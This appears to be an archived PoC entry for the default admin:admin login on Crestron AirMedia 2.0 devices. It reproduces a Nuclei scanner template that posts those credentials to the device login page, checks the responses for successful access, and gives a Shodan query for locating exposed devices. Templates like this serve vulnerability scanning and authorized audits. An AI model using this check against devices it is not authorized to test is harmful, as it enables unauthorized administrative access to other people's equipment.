---
title: 'crestron-airmedia-default-login: Crestron Airmedia 2.0 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: crestron
product: Crestron Airmedia
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/crestron/crestron-airmedia-default-login.yaml
biupoc_url: https://poc.biu.life/ti/DjPwdDZLk0vnJEwzqfLHlwADsY4Zq2PKl-A5xUtkNDre2pe_l5HdnQvYwYU08vT5C5R7yE61HM2PgQJYDcrCs0NnFppjgbbkCZraNNhQ
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/crestron/crestron-airmedia-default-login.yaml
- https://docs.crestron.com/en-us/8254/Content/Topics/Configuration.htm
- https://www.crestron.com/getmedia/a3eb4d0e-f317-4a42-bdbc-a94b9226b0ed/mg_og_am-100_1
- https://wiki.chiefintegrations.com/FAQ/What%20are%20the%20default%20Crestron%20logins
- https://www.avc-group.com/assets/products/Crestron/pdf/crestron-um-am200.pdf
- https://docs.crestron.com/en-us/7693/Content/Topics/Use-AirMedia.htm
---

# crestron-airmedia-default-login: Crestron Airmedia 2.0 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DjPwdDZLk0vnJEwzqfLHlwADsY4Zq2PKl-A5xUtkNDre2pe_l5HdnQvYwYU08vT5C5R7yE61HM2PgQJYDcrCs0NnFppjgbbkCZraNNhQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Crestron Airmedia
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Crestron AirMedia 2.0 devices contain default credentials (admin:admin) that allow unauthorized administrative access to device configuration and control.

## PoC

```yaml
id: crestron-airmedia-default-login

info:
  name: Crestron Airmedia 2.0 - Default Login
  author: Andrew Lentz
  severity: high
  description: |
    Crestron AirMedia 2.0 devices contain default credentials (admin:admin) that allow unauthorized administrative access to device configuration and control.
  metadata:
    verified: true
    max-request: 3
    product: crestron-device
    vendor: crestron
    shodan-query: html:"airmedia"
  tags: crestron,default-login,iot,misconfig,vuln

variables:
  username: admin
  password: admin

http:
  - raw:
      - |
        GET /userlogin.html HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /userlogin.html HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        login={{username}}&passwd={{password}}

      - |
        GET /webView/Network HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code_3 == 200'
          - 'contains(body_2, "userloginheader")'
          - 'contains(body_1, "Device Administration")'
          - 'contains_all(tolower(body_3), "/webview", "crestron")'
        condition: and
# digest: 4a0a00473045022100afdc3cbf26cf170f90bdd0b05341033f94ab10e4de991bb5270fdbebb072ac86022047fe4e90bfa77f10bb419d324717635768028c7119f074f033a633fa5d2e2b16:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_crestron-airmedia-default-login-crestron-airmedia-2-0-default-login.yaml`](../../pocs/2025/2025_crestron-airmedia-default-login-crestron-airmedia-2-0-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/crestron/crestron-airmedia-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/crestron/crestron-airmedia-default-login.yaml
- https://docs.crestron.com/en-us/8254/Content/Topics/Configuration.htm
- https://www.crestron.com/getmedia/a3eb4d0e-f317-4a42-bdbc-a94b9226b0ed/mg_og_am-100_1
- https://wiki.chiefintegrations.com/FAQ/What%20are%20the%20default%20Crestron%20logins
- https://www.avc-group.com/assets/products/Crestron/pdf/crestron-um-am200.pdf
- https://docs.crestron.com/en-us/7693/Content/Topics/Use-AirMedia.htm
